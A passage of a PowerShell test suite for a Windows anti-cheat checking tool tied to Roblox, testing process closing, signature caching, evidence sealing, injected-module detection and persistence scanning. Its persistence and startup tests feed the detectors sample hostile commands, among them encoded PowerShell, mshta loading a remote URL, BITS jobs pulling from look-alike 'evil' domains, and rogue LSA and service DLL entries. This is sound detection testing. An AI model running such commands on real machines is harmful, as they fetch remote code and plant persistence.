    @($a | Where-Object { $_.Basis -match 'same file name' }).Count -eq 1 -and @($b | Where-Object { $_.Basis -match 'same file name' }).Count -eq 0 -and @($b | Where-Object { $_.Strength -eq 'Strong' }).Count -eq 1 }
T executed launchers 'a folder is not called a launcher because its name ends in strap; the files of a launcher count' {
    $r = Join-Path $sandbox 'straps'; foreach ($p in 'Bootstrap\css', 'Newstrap', 'Oddstrap', 'Plain\Modifications', 'Two\Modifications') { [void][IO.Directory]::CreateDirectory((Join-Path $r $p)) }
    foreach ($p in 'Newstrap\Settings.json', 'Oddstrap\Oddstrap.exe', 'Plain\Settings.json', 'Plain\State.json', 'Two\Settings.json') { [IO.File]::WriteAllText((Join-Path $r $p), '{}') }; function Get-ThirdPartyLauncherNames { @('Bloxstrap') }
    ((Find-UnlistedLauncherFolders @($r) | Sort-Object) -join ',') -eq 'Newstrap,Oddstrap,Plain' }
T static launchers 'the tests leave no stand-in in the window they were started from' { ([IO.File]::ReadAllText($PSCommandPath) -split "`n" | Where-Object { $_ -match '^\s*(T |function |\$|foreach).*function:?\s?global:' -and $_ -notmatch "T static launchers" }).Count -eq 0 }

T static version 'every place in the script gives the same version' {
    $v = [regex]::Match($source, "(?m)^\`$global:ToolVersion = 'V([\d.]+)'").Groups[1].Value; $all = @([regex]::Matches($source, "(?m)^\`$global:HelperBuild = 'V([\d.]+)'|public const string Build = `"V([\d.]+)`"|^\`$global:BuildStamp = '([\d.]+) build") | ForEach-Object { $_.Groups[1].Value + $_.Groups[2].Value + $_.Groups[3].Value })
    $file = [regex]::Match((Split-Path -Leaf $Script), '^recrules_v([\d.]+)\.ps1$').Groups[1].Value; $v -and $all.Count -ge 9 -and @($all | Where-Object { $_ -ne $v }).Count -eq 0 -and (-not $file -or $file -eq $v) }

# ---- measured: speed of the flag lookups on the tester's real findings (only when a findings JSON path is supplied) ----
if ($env:RECTEST_FINDINGS -and (Test-Path -LiteralPath $env:RECTEST_FINDINGS)) {
    $j = Get-Content -LiteralPath $env:RECTEST_FINDINGS -Raw -Encoding UTF8 | ConvertFrom-Json
    $real = @($j.Findings | ForEach-Object { [PSCustomObject]@{ Id = $_.Id; Kind = $_.Kind; Area = $_.Area; Title = $_.Title; Detail = $_.Detail } })
    $passes = 9
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); for ($p = 0; $p -lt $passes; $p++) { foreach ($f in $real) { [void](Get-FindingInfoUncached $f) } }; $sw.Stop(); $old = $sw.Elapsed.TotalSeconds
    $global:FindingInfoCache = @{}
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); for ($p = 0; $p -lt $passes; $p++) { foreach ($f in $real) { [void](Get-FindingInfo $f) } }; $sw.Stop(); $new = $sw.Elapsed.TotalSeconds
    $same = $true; foreach ($f in $real) { $a = Get-FindingInfoUncached $f; $b = Get-FindingInfo $f; if ($a.Cat -ne $b.Cat -or $a.Pri -ne $b.Pri) { $same = $false } }
    Write-Output ('BENCH Get-FindingInfo on {0} real findings x {1} passes: uncached {2:N2} s, cached {3:N2} s; identical answers: {4}  [{5} {6}, NOT Windows PowerShell 5.1]' -f $real.Count, $passes, $old, $new, $same, $PSVersionTable.PSEdition, $PSVersionTable.PSVersion)
}


# ===================== V12.3.6: found in the first real run as Administrator =====================
if ($realPs -and (Test-Path -LiteralPath $realPs)) {
    T executed window 'a click in the window cannot pause the run, also after a question; the old setting comes back at the end' {
        $dir = Join-Path $sandbox 'click'; New-Item -ItemType Directory -Path $dir -Force | Out-Null; [IO.File]::WriteAllText((Join-Path $dir 'h.cs'), @($helperBlocks | Where-Object { $_ -match 'class RecNative' })[0])
        [IO.File]::WriteAllText((Join-Path $dir 'run.ps1'), @'
$o = ''; try {
    Add-Type -TypeDefinition ([IO.File]::ReadAllText((Join-Path $PSScriptRoot 'h.cs')))
    Add-Type -Namespace T -Name C -MemberDefinition '[DllImport("kernel32.dll")] public static extern IntPtr GetStdHandle(int w); [DllImport("kernel32.dll")] public static extern bool GetConsoleMode(IntPtr h, out uint m); [DllImport("kernel32.dll")] public static extern bool SetConsoleMode(IntPtr h, uint m);'
    function M { $m = [uint32]0; [void][T.C]::GetConsoleMode([T.C]::GetStdHandle(-10), [ref]$m); '0x{0:X}' -f $m }
    [void][T.C]::SetConsoleMode([T.C]::GetStdHandle(-10), 0x1F7); $a = M; $old = [RecNative]::NoClickPause(); $b = M; $again = [RecNative]::NoClickPause(); $back = [RecNative]::ClickPauseBack($old); $o = "$a|$b|$again|$back|$(M)"
} catch { $o = 'ERROR ' + $_.Exception.Message }
[IO.File]::WriteAllText((Join-Path $PSScriptRoot 'out.txt'), $o)
'@)
        # a window of its own: the tests may run without a console
        $si = New-Object System.Diagnostics.ProcessStartInfo($realPs, ('-NoProfile -ExecutionPolicy Bypass -File "{0}"' -f (Join-Path $dir 'run.ps1'))); $si.UseShellExecute = $true; $si.WindowStyle = 'Hidden'
        $pr = [System.Diagnostics.Process]::Start($si); if (-not $pr.WaitForExit(30000)) { $pr.Kill(); throw 'the window did not finish in 30 s' }
        $r = [IO.File]::ReadAllText((Join-Path $dir 'out.txt')); if ($r -ne '0x1F7|0x1B7|-1|True|0x1F7') { throw $r }; $true }
}
T static window 'the click setting is switched before the first question of the main run and put back with the rest of the window' {
    $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $c = $m.IndexOf('[RecNative]::NoClickPause()')
    $c -gt 0 -and $c -lt $m.IndexOf('Read-Host') -and @($top | Where-Object { $_.Name -eq 'Restore-PlayerWindow' })[0].Extent.Text -match 'ClickPauseBack' }
T executed closing 'a game that needs time to close is waited for, and nobody is asked to close it' {
    $script:looks = 0; $script:kills = 0; function Get-Process { $script:looks++; if ($script:looks -le 6) { [PSCustomObject]@{ Id = 5; ProcessName = 'RobloxPlayerBeta' } } }; function Stop-Process { $script:kills++ }
    (Stop-RobloxGame) -eq 1 -and $script:looks -eq 7 -and $script:kills -eq 1 }
T executed closing 'a game that cannot be stopped ends the wait and leaves the reason in the record' {
    function Get-Process { [PSCustomObject]@{ Id = 5; ProcessName = 'RobloxPlayerBeta' } }; function Stop-Process { throw 'Access is denied' }
    (Stop-AndWait @('x') 1) -eq 1 -and ($global:TestCustody -join ' ') -match 'did not close :: RobloxPlayerBeta; waited .*Access is denied' }
T executed closing 'nothing open: nothing is stopped and there is no wait' { function Stop-Process { throw 'must not' }; (Stop-RobloxGame) -eq 0 -and (Stop-AndWait @('x')) -eq 0 }
if ($realPs -and (Test-Path -LiteralPath $realPs)) {
    T executed speed 'signatures read a few at a time are the same as one by one, and a changed file is read again' {
        $global:SigCache = @{}; $global:SigStamp = @{}; $global:CacheTime = @{}; function Test-RobloxRunning { $false }
        $f = @("$env:SystemRoot\explorer.exe", $realPs, "$env:SystemRoot\System32\kernel32.dll", "$env:SystemRoot\System32\cmd.exe"); $x = Join-Path $sandbox 'plain.exe'; [IO.File]::WriteAllText($x, 'MZ no signature'); $f += $x
        Read-SigAhead $f; $n = $global:SigCache.Count; $a = @($f | ForEach-Object { $s = Get-SigInfo $_; "$($s.Status)|$($s.Cn)|$($s.Publisher)" }) -join "`n"
        $global:SigCache = @{}; $global:SigStamp = @{}; $global:CacheTime = @{}; $b = @($f | ForEach-Object { $s = Get-SigInfo $_; "$($s.Status)|$($s.Cn)|$($s.Publisher)" }) -join "`n"
        $before = $global:SigStamp[$x.ToLower()]; [IO.File]::WriteAllText($x, 'MZ something longer than before'); [void](Get-SigInfo $x)
        ($n -ge 4 -or [Environment]::ProcessorCount -lt 4) -and $a -eq $b -and $a -match 'Valid\|' -and $global:SigStamp[$x.ToLower()] -ne $before }
}
T executed speed 'nothing is read ahead while the game is open' {
    $global:SigCache = @{}; function Test-RobloxRunning { $true }; Read-SigAhead @(1..6 | ForEach-Object { Join-Path $sandbox "n$_.exe" }); $global:SigCache.Count -eq 0 }
T executed speed 'the direct fingerprint is the same as that of Get-FileHash, also for an empty file; a missing or locked file is named unreadable' {
    $a = Join-Path $sandbox 'h1.bin'; [IO.File]::WriteAllBytes($a, [byte[]](1..200)); $b = Join-Path $sandbox 'h2.bin'; [IO.File]::WriteAllBytes($b, [byte[]]@())
    $same = @($a, $b | Where-Object { (Get-FileShaUncached $_ -OwnArtifact) -ceq (Get-FileHash -LiteralPath $_ -Algorithm SHA256).Hash }).Count
    $l = [IO.File]::Open($a, 'Open', 'ReadWrite', 'None'); try { $locked = Get-FileShaUncached $a -OwnArtifact } finally { $l.Dispose() }
    $same -eq 2 -and $locked -eq 'UNREADABLE' -and (Get-FileShaUncached (Join-Path $sandbox 'not there.bin') -OwnArtifact) -eq 'UNREADABLE' }
T executed speed 'the check of the finished zip handles 2,000 files in seconds and still names a file that is not in the seal' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList; $inZip = @{}; foreach ($i in 1..2000) { $inZip["d/f$i.pf"] = 'A' * 64 }; $inZip['extra.txt'] = 'B' * 64; $inZip['00_MANIFEST.json'] = 'C' * 64; $inZip['SEAL.txt'] = 'D' * 64
    $z = Join-Path $sandbox 'big.zip'; $zip = [System.IO.Compression.ZipFile]::Open($z, 'Create')
    $man = @{ Files = @($inZip.Keys | Where-Object { $_ -notin 'SEAL.txt', '00_MANIFEST.json' } | ForEach-Object { @{ File = $_; Sha256 = $inZip[$_] } }); ZipEntriesAtManifestTime = @() } | ConvertTo-Json -Depth 4 -Compress
    $seal = @($inZip.Keys | Where-Object { $_ -notin 'SEAL.txt', 'extra.txt' } | ForEach-Object { '{0}  {1}' -f $inZip[$_], $_ }) -join "`r`n"
    foreach ($e in @(@('00_MANIFEST.json', $man), @('SEAL.txt', $seal))) { $w = New-Object System.IO.StreamWriter($zip.CreateEntry($e[0]).Open()); $w.Write($e[1]); $w.Dispose() }; $zip.Dispose()
    function Get-ZipEntryHashes { $inZip }; $o = Join-Path $sandbox 'bigout'; [void][IO.Directory]::CreateDirectory($o); $c = [System.Diagnostics.Stopwatch]::StartNew(); Invoke-PostSealCheck $z $o 'B'; $sec = $c.Elapsed.TotalSeconds
    $t = [IO.File]::ReadAllText((Join-Path $o 'QUALITY-CHECK-B.txt')); if ($sec -gt 10) { throw "took $sec s" }; if ($t -notmatch '1 zip entr') { throw $t }; $t -match '\[OK\] Evidence manifest is complete: all 2001' -and $t -match '0 entr\(ies\) changed or missing, 1 zip entr\(ies\) not in the seal' }
T static progress 'the player sees what is happening while the files are packed' {
    $b = @($top | Where-Object { $_.Name -eq 'Save-FinalPackage' })[0].Extent.Text; @(1..4 | Where-Object { $b -match "Step $_ of 4" }).Count -eq 4 -and $source -match 'Packing your files\. This usually takes' }


# ---- V12.3.7: L1, L2, L3 ----
$script:starters = @(1..3 | ForEach-Object { Join-Path (Split-Path -Parent $Script) "L$_.cmd" })
if ($realPs -and (Test-Path -LiteralPath $realPs) -and @($starters | Where-Object { Test-Path -LiteralPath $_ }).Count -eq 3) {
    T executed starters 'L1, L2 and L3 start the script next to them with the right level, also from a folder with a difficult name' {
        $dir = Join-Path $sandbox "it's a (test) & more"; [void][IO.Directory]::CreateDirectory($dir); $got = @()
        [IO.File]::WriteAllText((Join-Path $dir 'recrules_v0.ps1'), "param([string]`$StartLevel = '')`n[IO.File]::WriteAllText((Join-Path `$PSScriptRoot ('level' + `$StartLevel + '.txt')), 'x')")
        foreach ($n in 1..3) {
            # the same file without the Administrator question and without the window that stays open
            $c = [IO.File]::ReadAllText($starters[$n - 1]); $t = $c.Replace('-Verb RunAs', '-WindowStyle Hidden -Wait').Replace('-NoExit ', ''); if ($t.Length -eq $c.Length) { throw 'the file is not as expected' }; [IO.File]::WriteAllText((Join-Path $dir "L$n.cmd"), $t)
            $si = New-Object System.Diagnostics.ProcessStartInfo((Join-Path $dir "L$n.cmd")); $si.UseShellExecute = $true; $si.WindowStyle = 'Hidden'; $pr = [System.Diagnostics.Process]::Start($si); if (-not $pr.WaitForExit(30000)) { $pr.Kill(); throw "L$n did not finish" }
            if ([IO.File]::Exists((Join-Path $dir "level$n.txt"))) { $got += $n }
        }
        ($got -join ',') -eq '1,2,3' }
}
T executed starters 'a level that was passed on is used, anything else is asked for' {
    $i = $source.IndexOf('$tier = $null; if ($StartLevel'); $code = [scriptblock]::Create($source.Substring($i, $source.IndexOf('$themes = @{', $i) - $i) + "`n`$tier")
    $o = @(); foreach ($StartLevel in '1', 'L2', 'l3') { $o += & $code }; foreach ($StartLevel in '', '4', '12') { $global:Answers.Enqueue('9'); $global:Answers.Enqueue('2'); $o += & $code }
    ($o -join ',') -eq '1,2,3,2,2,2' -and $global:Answers.Count -eq 0 }
T executed starters 'the script can still be run as text (irm | iex) with its parameter line' { [void][scriptblock]::Create(($source -replace '#Requires.*', '')); $t = $source.Substring(0, $source.IndexOf('# This has to stay the first thing that runs')) + "'level=[' + `$StartLevel + ']'"; (Invoke-Expression ($t -replace '#Requires.*', '')) -eq 'level=[]' }


# ---- V12.3.8: what the player reads about closed programs ----
T executed browser 'L2 says the browser can be opened again and does not ask to close it, L3 does; services are never the player''s job' {
    function Write-Host($Object) { $script:said += [string]$Object + "`n" }; $global:AppStateAfter = [PSCustomObject]@{ Discord = 0; Vpn = @() }; $global:AllowSystemChanges = $true; $o = @{}
    $row = { param($n, $st, $sus = $false) [PSCustomObject]@{ Name = $n; Status = $st; Suspicious = $sus; Signed = -not $sus } }
    $global:CloseLog = @((& $row 'chrome.exe' 'Failed to close: x'), (& $row 'XboxService.exe' 'Left running (Windows service)'))
    try { foreach ($tier in '2', '3') { $script:said = ''; Show-ReopenWarning; $o[$tier] = $script:said }
        $tier = '2'; $global:CloseLog = @((& $row 'chrome.exe' 'Failed to close: x' $true), (& $row 'game.exe' 'Failed to close: x')); $script:said = ''; Show-ReopenWarning; $fake = $script:said } finally { $global:CloseLog = @() }
    $o['2'] -match 'BROWSER  \(did it close\? Open it again now' -and $o['2'] -notmatch 'still open' -and $o['3'] -match 'still open: chrome\.exe\)' -and $o['3'] -match 'Not even a browser' -and ($o['2'] + $o['3']) -notmatch 'XboxService' -and $fake -match 'still open: chrome\.exe, game\.exe' }
T executed browser 'a program that ended by itself while it was being closed counts as closed; a service is not shown to the player' {
    . $closeStubs; $script:said = ''; function Write-Host($Object) { $script:said += [string]$Object + "`n" }; function Get-ProcTable { Row 'powershell.exe' $PID 50; Row 'part.exe' 70; Row 'svc.exe' 71; Row 'stuck.exe' 72 }
    function Get-CimInstance { [PSCustomObject]@{ ProcessId = 71; Name = 'Svc' } }; $script:asked = @{}; function taskkill { $global:LASTEXITCODE = 128; 'not found' }; function Stop-Process { throw 'cannot' }
    function Get-Process { param($Id) $script:asked["$Id"]++; if ($Id -ne 70 -or $script:asked["$Id"] -eq 1) { [PSCustomObject]@{ Id = $Id; StartTime = $script:t0 } } }
    Invoke-CloseNonEssential; $st = @{}; foreach ($x in $global:CloseLog) { $st[$x.Name] = $x.Status }; $global:CloseLog = @()
    $st['part.exe'] -eq 'Closed (already exited)' -and $st['stuck.exe'] -like 'Failed*' -and $st['svc.exe'] -eq 'Left running (Windows service)' -and $script:said -notmatch 'svc\.exe|part\.exe' -and $script:said -match 'Could NOT be closed[^\n]*\n\s+stuck\.exe' -and $script:said -notmatch 'Could NOT[\s\S]*svc\.exe' }
T executed browser 'the closing step names no closed program on screen but keeps every name for staff; read-only mode still lists them' {
    . $closeStubs; function Write-Host($Object) { $script:said += [string]$Object + "`n" }; function Invoke-ManualCloseRecheck { }; function Get-ProcTable { Row 'powershell.exe' $PID 50; Row 'medal.exe' 60; Row 'spotify.exe' 61; Row 'game.exe' 62; Row 'game.exe' 64 }
    $said = @{}; $names = @{}; $dup = @{}
    try { foreach ($mode in $true, $false) { $script:said = ''; $global:AllowSystemChanges = $mode; Invoke-CloseNonEssential; $said["$mode"] = $script:said; $names["$mode"] = (@($global:CloseLog | ForEach-Object { $_.Name } | Sort-Object) -join ','); $dup["$mode"] = @($global:DuplicateReport).Count } } finally { $global:AllowSystemChanges = $true; $global:CloseLog = @() }
    $said['True'] -match 'Closing apps that are not needed' -and $said['True'] -match 'Done\.' -and $said['True'] -notmatch '\.exe|process number' -and $names['True'] -eq 'game.exe,game.exe,spotify.exe' -and $dup['True'] -eq 2 -and $said['False'] -match 'spotify\.exe' -and $said['False'] -match 'game\.exe' }
T static browser 'L2 and L3 warn about the browser before the player types YES' {
    $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $a = $m.IndexOf('Your BROWSER closes too. That is normal'); $b = $m.IndexOf('Your BROWSER closes too. Keep it closed'); $y = $m.IndexOf('Type YES to start'); $a -gt 0 -and $b -gt $a -and $y -gt $b }

# ---- false alarms from the first real L2 run: each one is gone, and the real case next to it is still reported ----
$gameStubs = {
    $script:gsig = @{ 'C:\R\RobloxPlayerBeta.exe' = 'Roblox Corporation'; 'C:\Windows\System32\kernelbase.dll' = 'Microsoft Windows'; 'C:\Windows\System32\user32.dll' = 'Microsoft Windows' }
    function Get-SigInfo($path) { $c = $script:gsig[[string]$path]; [PSCustomObject]@{ Status = $(if ($c) { 'Valid' } else { 'NotSigned' }); Cn = $c; Publisher = "CN=$c" } }
    function Test-TrustedWindowsPath($p) { $p -like 'C:\Windows\System32\*' }
    function Get-GameModuleLines { 'M|KERNELBASE.dll|7ffa7c7c0000|100|C:\Windows\System32\kernelbase.dll'; 'M|USER32.dll|7ffa7ce50000|100|C:\Windows\System32\user32.dll'; 'M|evil.dll|7ffa10000000|100|C:\Users\a\evil.dll' }
    function Get-FileHeader($p) { if ($p -match 'kernelbase') { 'AA;1000' } elseif ($p -match 'user32') { 'BB;2000' } else { 'CC;3000' } }
    $script:gi = { param($n, $heads, $state = 'IMAGE', $cmp = 'MATCH', $path = 'C:\R\RobloxPlayerBeta.exe') $global:Findings.Clear(); $global:FindingKeys = @{}; Report-GameImage 5 $path @('OK', '0', '0', "$n", '0x1', $state, $cmp, '0', '', $heads); @($global:Findings | ForEach-Object { $_.Title + ' ## ' + $_.Detail + ' ## ' + (Get-Classification $_ (Get-FindingInfo $_)) }) }
}
T executed gamecopies 'Roblox''s own copies of Windows files are background information' {
    . $gameStubs; $a = @(& $script:gi 2 '7FFA7C7C0000;AA;1000,7FFA7CE50000;BB;2000'); $a.Count -eq 1 -and $a[0] -match 'own copies of Windows files.*kernelbase\.dll, user32\.dll ## Informational$' }
T executed gamecopies 'a hidden program in Roblox is still a strong concern: unknown address, wrong size, not a Windows file, or more than were listed' {
    . $gameStubs; $ok = $true
    foreach ($h in '1234560000;AA;1000', '7FFA7C7C0000;AA;9999', '7FFA10000000;CC;3000', '') { $a = @(& $script:gi 1 $h); if ($a.Count -ne 1 -or $a[0] -notmatch 'manual-mapped.*## Strong concern$') { $ok = $false } }
    $b = @(& $script:gi 2 '7FFA7C7C0000;AA;1000,1234560000;AA;1000'); $ok -and $b.Count -eq 2 -and @($b | Where-Object { $_ -match 'manual-mapped.*1 region\(s\) at 0x1234560000 ## Strong concern$' }).Count -eq 1 }
T executed gamecopies 'a Windows file whose signature is not valid does not explain a copy' {
    . $gameStubs; $script:gsig.Remove('C:\Windows\System32\kernelbase.dll'); $a = @(& $script:gi 1 '7FFA7C7C0000;AA;1000'); $a.Count -eq 1 -and $a[0] -match '## Strong concern$' }
T executed gamecopies 'the game running from a mapped copy of its own signed file is information; private memory, another file or another signer is a strong concern' {
    . $gameStubs; $m = 'NOT_IMAGE(type 0x40000)'; $a = @(& $script:gi 0 '' $m); $ok = $a.Count -eq 1 -and $a[0] -match 'mapped copy of its own signed file.*## Informational$'
    foreach ($b in @(@(& $script:gi 0 '' 'NOT_IMAGE(type 0x20000)'), @(& $script:gi 0 '' $m 'NA'), @(& $script:gi 0 '' $m 'MATCH' 'C:\R\fake.exe'))) { if (@($b).Count -ne 1 -or $b -notmatch 'hollowing.*## Strong concern$') { $ok = $false } }
    $c = @(& $script:gi 0 '' $m 'MISMATCH(x)'); $ok -and $c.Count -eq 2 -and @($c | Where-Object { $_ -match '## Strong concern$' }).Count -eq 2 }
T executed guardlog 'the OneDrive helper that Windows starts is no flag; the same name elsewhere, or started by another program, is' {
    function Get-ProcessAuditEvents {}; function Test-ProtectedLocation($l) { $l -eq 'Windows' }
    function Get-ProcVerdict($n, $p) { [PSCustomObject]@{ Class = $(if ($p -like 'C:\Windows\*') { 'Windows' } else { 'Signed' }); Verified = $true; Unreadable = $false; Mismatch = $false; Reason = 'r'; Location = $(if ($p -like 'C:\Windows\*') { 'Windows' } else { 'User' }); Path = $p; Signer = 'Microsoft Corporation' } }
    $od = 'C:\Users\a\AppData\Local\Microsoft\OneDrive\26.1.2\FileCoAuth.exe'
    Use-Guard { New-GProc 931 200 'FileCoAuth.exe' $od 1; New-GProc 932 200 'FileCoAuth.exe' 'C:\Users\a\Stuff\FileCoAuth.exe' 2; New-GProc 933 300 'FileCoAuth.exe' $od 3 } @((New-SProc 200 1 'svchost.exe' 'C:\Windows\System32\svchost.exe'), (New-SProc 300 1 'other.exe' 'C:\Users\a\other.exe'))
    Convert-GuardLog; $d = @($global:Findings | Where-Object { $_.Title -match 'outside the Windows/Program Files' } | ForEach-Object { $_.Detail }) -join "`n"; $d -notmatch 'number 931' -and $d -match 'number 932' -and $d -match 'number 933' }
T executed guardlog 'a program that started before the match is not said to have started during it' {
    function Get-ProcessAuditEvents {}; function Get-ProcVerdict($n, $p) { & $script:gverdict $n $p }; function Test-ProtectedLocation($l) { $l -eq 'Windows' }
    Use-Guard { New-GProc 941 100 'early.exe' 'D:\t\early.exe' 1; New-GProc 942 100 'late.exe' 'D:\t\late.exe' 60 } @((New-SProc 100 1 'explorer.exe' 'C:\Windows\explorer.exe'))
    $global:MatchStart = $script:gm.AddSeconds(30); Convert-GuardLog; $e = @($global:Findings | Where-Object { $_.Kind -eq 'RULE' -and $_.Detail -match 'early' }); $l = @($global:Findings | Where-Object { $_.Kind -eq 'RULE' -and $_.Detail -match 'late\.exe' })
    $e.Count -eq 1 -and $e[0].Title -match 'before the match$' -and $l.Count -eq 1 -and $l[0].Title -match 'during the match$' }
T executed persistence 'a Microsoft download job with an empty command is no flag; a command or an unknown address is' {
    function Get-Item { throw (New-Object System.Management.Automation.ItemNotFoundException 'none') }; function Get-ChildItem { }
    $script:jobs = @(@('one', 'https://g.live.com/x', ' '), @('two', 'http://a.dl.delivery.mp.microsoft.com/x', ' '), @('three', 'https://g.live.com/x', 'C:\evil.exe'), @('four', 'https://evil-live.com/x', ''), @('five', 'https://live.com.evil.net/x', ' '))
    function Get-BitsTransfer { foreach ($j in $script:jobs) { [PSCustomObject]@{ DisplayName = $j[0]; JobState = 'Transferred'; NotifyCmdLine = $j[2]; FileList = @([PSCustomObject]@{ RemoteName = $j[1] }) } } }
    Scan-PersistenceExtra 'x'; $d = @($global:Findings | Where-Object { $_.Title -match 'BITS' } | ForEach-Object { $_.Detail }) -join "`n"; $d -notmatch "job '(one|two)'" -and $d -match "job 'three'" -and $d -match "job 'four'" -and $d -match "job 'five'" }
T executed startup 'a signed program in AppData\Roaming is no flag; unsigned, a script runner, Downloads and Temp still are' {
    function Get-SigInfo($p) { [PSCustomObject]@{ Status = $(if ($p -match 'bad') { 'NotSigned' } else { 'Valid' }); Cn = 'x'; Publisher = 'x' } }
    foreach ($n in '$global:ToolStrongRx', '$global:ToolCmdRx', '$global:MacroRx') { Import-Assignment $n }
    $u = 'C:\Users\a\'; foreach ($p in 'AppData\Roaming\Zoom\bin\Zoom.exe', 'AppData\Roaming\x\bad.exe', 'AppData\Roaming\x\python.exe', 'Downloads\good.exe', 'AppData\Roaming\Temp\good2.exe') { Test-StartupTarget 'Scheduled task' $p ($u + $p) }
    $d = @($global:Findings | ForEach-Object { $_.Detail }) -join "`n"; $d -notmatch 'Zoom' -and $d -match 'bad\.exe' -and $d -match 'python\.exe' -and $d -match 'Downloads' -and $d -match 'good2' }
T executed startup 'a startup entry that uses a script runner is judged by the file or command the runner is given' {
    function Get-SigInfo($p) { [PSCustomObject]@{ Status = $(if ($p -match 'bad') { 'NotSigned' } else { 'Valid' }); Cn = 'x'; Publisher = 'x' } }
    foreach ($n in '$global:ToolStrongRx', '$global:ToolCmdRx', '$global:MacroRx') { Import-Assignment $n }
    $w = "$env:WINDIR\System32"; $no = @()
    $flagged = @('powershell.exe -WindowStyle Hidden -File C:\Users\a\Documents\x.ps1', 'powershell -File C:\Users\a\Documents\x.ps1', ('"{0}\wscript.exe" "C:\Users\a\AppData\Roaming\x.vbs"' -f $w), "$w\rundll32.exe C:\Tools\bad.dat,Run", 'powershell.exe -enc QQBCAEMARABFAEYARwBIAEkASgA=', 'mshta.exe https://example.invalid/a', 'cmd /c start "" "C:\Tools\bad one.exe"')
    foreach ($c in $flagged) { $global:Findings.Clear(); $global:FindingKeys = @{}; Test-StartupTarget 'Startup entry' $c $c; if ($global:Findings.Count -ne 1) { $no += "missed: $c" } }
    foreach ($c in "`"$w\rundll32.exe`" $w\shell32.dll,Control_RunDLL", "$w\rundll32.exe sysmain.dll,PfSvWsSwapAssessmentTask", 'cmd.exe /c echo hi', 'cmd /c C:\Tools\good.exe > C:\Tools\bad.log', "$w\notepad.exe C:\Tools\bad.txt") { $global:Findings.Clear(); $global:FindingKeys = @{}; Test-StartupTarget 'Scheduled task' $c $c; if ($global:Findings.Count -ne 0) { $no += "wrong: $c" } }
    $r = Get-RunnerTarget '"C:\Python313\pythonw.exe" main.py' 'C:\Tools\app'; if (@($r.Files) -join ',' -ne 'C:\Tools\app\main.py') { $no += 'working folder' }
    if ($no.Count) { $no -join '; ' } else { $true } }
T executed startup 'an unsigned program in the Windows or Program Files folders is reported for a task; Run keys and Store apps are left out' {
    function Get-SigInfo($p) { [PSCustomObject]@{ Status = $(if ($p -match 'bad') { 'NotSigned' } else { 'Valid' }); Cn = 'x'; Publisher = 'x' } }
    foreach ($n in '$global:ToolStrongRx', '$global:ToolCmdRx', '$global:MacroRx') { Import-Assignment $n }
    $a = "$env:WINDIR\bad.exe"; $b = "$env:ProgramFiles\x\bad.exe"; $c = "$env:ProgramFiles\WindowsApps\x\bad.exe"; $d = "$env:WINDIR\good.exe"
    foreach ($p in $a, $b, $c, $d) { Test-StartupTarget 'Scheduled task' $p ('"{0}" ' -f $p) }; $n1 = $global:Findings.Count
    Test-StartupTarget 'Startup entry' $a ('"{0}" ' -f $a); $n1 -eq 2 -and $global:Findings.Count -eq 2 }
T executed startup 'a task in the Microsoft folder that starts something unsigned is reported' {
    function Get-SigInfo($p) { [PSCustomObject]@{ Status = $(if ($p -match 'bad') { 'NotSigned' } else { 'Valid' }); Cn = 'x'; Publisher = 'x' } }
    foreach ($n in '$global:ToolStrongRx', '$global:ToolCmdRx', '$global:MacroRx') { Import-Assignment $n }
    function Test-Path { $false }; function New-Object { throw 'none' }; function Get-UserFolders {}; function Get-Item { throw 'none' }
    function Get-ScheduledTask { foreach ($e in 'bad.exe', 'good.exe') { [PSCustomObject]@{ State = 'Ready'; TaskPath = '\Microsoft\Windows\X\'; TaskName = $e; Actions = @([PSCustomObject]@{ Execute = "%windir%\$e"; Arguments = ''; WorkingDirectory = '' }) } } }
    Scan-Startup 'x'; $d = @($global:Findings | ForEach-Object { $_.Detail }) -join "`n"; $d -match 'X\\bad\.exe' -and $d -notmatch 'X\\good\.exe' }
T executed libpersistence 'the rarer places where Windows starts programs are read' {
    . $lib; New-LibContext; FInit; $w = $global:FWinDir
    $script:kv = @{ 'S1' = @{ MonitorProcess = 'C:\x\m.exe' }; 'A1' = @{ StubPath = 'C:\Tools\bad.exe /go' }; 'A2' = @{ StubPath = '/UserInstall' }; 'A3' = @{ StubPath = "$w\System32\good.exe" }; 'G1' = @{ Script = 'C:\x\g.bat'; Parameters = '' } }
    function Get-ChildItem($Path) { $k = $(switch -Regex ($Path) { 'SilentProcessExit' { 'S1' } '^HKLM:.SOFTWARE.Microsoft.Active' { 'A1', 'A2', 'A3' } '^HKLM.*Group Policy' { 'G1' } }); foreach ($i in $k) { [PSCustomObject]@{ PSPath = $i; Name = "k\$i" } } }
    function Get-ItemProperty { param($Path, $LiteralPath) $p = "$Path$LiteralPath"
        if ($script:kv.ContainsKey($p)) { return [PSCustomObject]$script:kv[$p] }
        if ($p -match 'Control.Lsa$') { return [PSCustomObject]@{ 'Authentication Packages' = @('msv1_0', 'badauth'); 'Security Packages' = @('""'); 'Notification Packages' = @('scecli') } }
        if ($p -match 'HKCU:.Environment') { return [PSCustomObject]@{ UserInitMprLogonScript = 'C:\x\l.bat' } }
        if ($p -match 'Services.evil.Parameters') { return [PSCustomObject]@{ ServiceDll = 'C:\Tools\badsvc.dll' } }
        if ($p -match 'Winlogon$' -and $p -match 'HKLM') { return [PSCustomObject]@{ Shell = 'explorer.exe' } } }
    function Test-Path { $false }; function FWindowsFile { $false }; function FSig($p) { if ($p -match 'bad') { New-FSig 'NotSigned' } else { New-FSig 'Valid' 'Microsoft' } }
    function Get-CimInstance { param($ClassName, $Namespace) if (-not $Namespace) { [PSCustomObject]@{ Name = 'evil'; StartMode = 'Auto'; PathName = "$w\System32\svchost.exe -k x" }; [PSCustomObject]@{ Name = 'ps'; StartMode = 'Auto'; PathName = 'powershell.exe -enc QQBCAEMARABFAEYARwBIAEkASgA=' } } }
    FScanPersistence; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $x = @($c | ForEach-Object { $_.Title + ' ' + $_.Detail }) -join "`n"
    $miss = @(foreach ($r in 'SilentProcessExit', 'logon script is set', 'group policy', 'c:\\tools\\bad\.exe', 'badauth\.dll', 'badsvc\.dll', 'service gives a script runner') { if ($x -notmatch $r) { $r } })
    if ($miss.Count -or $c.Count -ne 7) { "missing: $($miss -join ', '); count $($c.Count): $x" } else { $true } }
